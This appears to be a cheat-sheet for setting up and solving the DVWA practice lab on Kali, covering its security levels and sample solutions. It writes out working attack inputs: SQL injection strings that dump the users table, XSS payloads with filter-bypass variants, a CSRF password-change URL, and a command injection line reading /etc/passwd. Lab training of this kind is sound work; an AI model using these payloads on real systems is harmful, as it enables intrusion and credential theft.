# Introduction
+ DVWA (Damn Vulnerable Web Application) is a deliberately vulnerable PHP/MySQL web app built for learning web attacks hands-on.
+ Ships in Kali as a pre-configured local web service with `dvwa-start` / `dvwa-stop` helper scripts that manage Apache/MySQL for you.
+ Each classic vulnerability class ships at four security levels: **Impossible** (correctly coded reference), **High**, **Medium**, **Low** — compare code as you go.
+ Covers SQLi, XSS (reflected/stored/DOM), CSRF, Command Injection, File Inclusion/Upload, Brute Force — the core OWASP training set.

# Commands
1. **Start the DVWA stack (Apache + MySQL + seed db):**
```bash
$ sudo dvwa-start
```
+ Checks/starts services and initializes the DVWA database on first run.

2. **Open the app and log in:**
```bash
$ xdg-open http://localhost/dvwa
```
+ Default credentials: `admin` / `password`; then click **Create / Reset Database** once.

3. **Solve the SQL Injection level the manual way (Low):**
```text
Input:  ' OR 1=1 -- -
```
+ The backend concatenates your input into `SELECT ... WHERE id='...'`; use `1' UNION SELECT user, password FROM users -- -` to pull the user table, then crack hashes with john.

4. **Solve Reflected XSS by just injecting the alert (Low):**
```text
<script>alert('XSS')</script>
```
+ Medium strips `<script>` — try `it's <ScRiPt>`,`<img src=x onerror=alert(1)>` or case/encoding tricks; Impossible is patched and teaching-only.

5. **Solve CSRF replaying the change-password request (Low):**
```text
http://localhost/dvwa/vulnerabilities/csrf/?password_new=hacked&password_conf=hacked&Change=Change
```
+ Trail with a hosted HTML `<img src="...">` page; High adds a token check — read the Impossible source to see the fix.

6. **Command Injection (Low) — command chaining:**
```text
Input: ; cat /etc/passwd
```
+ Medium filters `;` → use `&&`, `||` or `|`.

7. **Stop the stack when done:**
```bash
$ sudo dvwa-stop
```

## Levels (set top-right)
+ **Low** = raw vulnerable code; **Medium** = naive filters (str_replace, simple tokens) meant to be bypassed; **High** = real protections with one logical gap each; **Impossible** = sanitized reference implementation to read after you land the hit.

## Notes
+ Install on Kali: `apt install dvwa` (helper scripts are `dvwa-start`/`dvwa-stop`).
+ Arch: not packaged — `git clone https://github.com/digininja/DVWA`, set up MariaDB + PHP manually, or run the official Docker image.
+ Reset anytime: at http://localhost/dvwa/setup.php click **Create / Reset Database** to wipe your damage; Juice Shop (see its note) is a good app-based follow-up lab.
